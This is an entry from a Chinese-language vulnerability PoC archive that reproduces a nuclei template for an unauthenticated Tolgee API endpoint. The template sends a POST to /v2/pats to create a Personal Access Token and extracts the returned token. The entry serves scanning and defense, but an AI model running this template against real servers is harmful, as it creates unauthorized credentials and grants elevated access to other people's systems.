---
title: 'tolgee-api-anonymous: Tolgee API - Misconfiguration Anonymous Access'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Tolgee API
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/tolgee-api-anonymous.yaml
biupoc_url: https://poc.biu.life/ti/b_ZTsTkCDzCsKWkDA_8FmMdJFPD1Ujkd22Yg8-rhctuAQx9YxzeSoszmgb_xwWojh1_wavkZiC50EARofIdg4VXBhLZumgUmMEBVw5JmEtzcYwE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/tolgee-api-anonymous.yaml
- https://s4e.io/tools/tolgee-api-configuration-Anonymous-access-misconfiguration-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.tolgee.io/api
- https://tolgee.io/blog/new-api-keys-and-pats
- https://docs.tolgee.io/platform/self_hosting/configuration
---

# tolgee-api-anonymous: Tolgee API - Misconfiguration Anonymous Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/b_ZTsTkCDzCsKWkDA_8FmMdJFPD1Ujkd22Yg8-rhctuAQx9YxzeSoszmgb_xwWojh1_wavkZiC50EARofIdg4VXBhLZumgUmMEBVw5JmEtzcYwE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Tolgee API
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The Tolgee API exposes the `/v2/pats` endpoint without requiring authentication, allowing attackers to create Personal Access Tokens (PATs). These tokens can then be leveraged to interact with the API and gain elevated privileges.

## PoC

```yaml
id: tolgee-api-anonymous

info:
  name: Tolgee API - Misconfiguration Anonymous Access
  author: matejsmycka
  severity: medium
  description: |
    The Tolgee API exposes the `/v2/pats` endpoint without requiring authentication, allowing attackers to create Personal Access Tokens (PATs). These tokens can then be leveraged to interact with the API and gain elevated privileges.
  reference:
    - https://docs.tolgee.io/api
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"tolgee"
  tags: api,tolgee,misconfig,intrusive,vuln

variables:
  string: "{{to_lower('{{randstr}}')}}"

http:
  - raw:
      - |
        POST /v2/pats HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip

        {"description":"{{string}}"}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"token":'
          - '"createdAt"'
        condition: and

      - type: word
        part: content_type
        words:
          - application/hal+json

      - type: status
        status:
          - 201

    extractors:
      - type: regex
        part: body
        regex:
          - '"token"\s*:\s*"([^"]+)"'
# digest: 4a0a00473045022100e23031084113d1d0adb27e474a21d1985b57ee43d92af9b18387874a40b4dd640220604e7e1f30b2236ade05e8fb36633bcda1cba35add907b312a7dd7fb787b728c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tolgee-api-anonymous-tolgee-api-misconfiguration-anonymous-access.yaml`](../../pocs/2025/2025_tolgee-api-anonymous-tolgee-api-misconfiguration-anonymous-access.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/tolgee-api-anonymous.yaml
- https://s4e.io/tools/tolgee-api-configuration-Anonymous-access-misconfiguration-detection-scanner
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.tolgee.io/api
- https://tolgee.io/blog/new-api-keys-and-pats
- https://docs.tolgee.io/platform/self_hosting/configuration
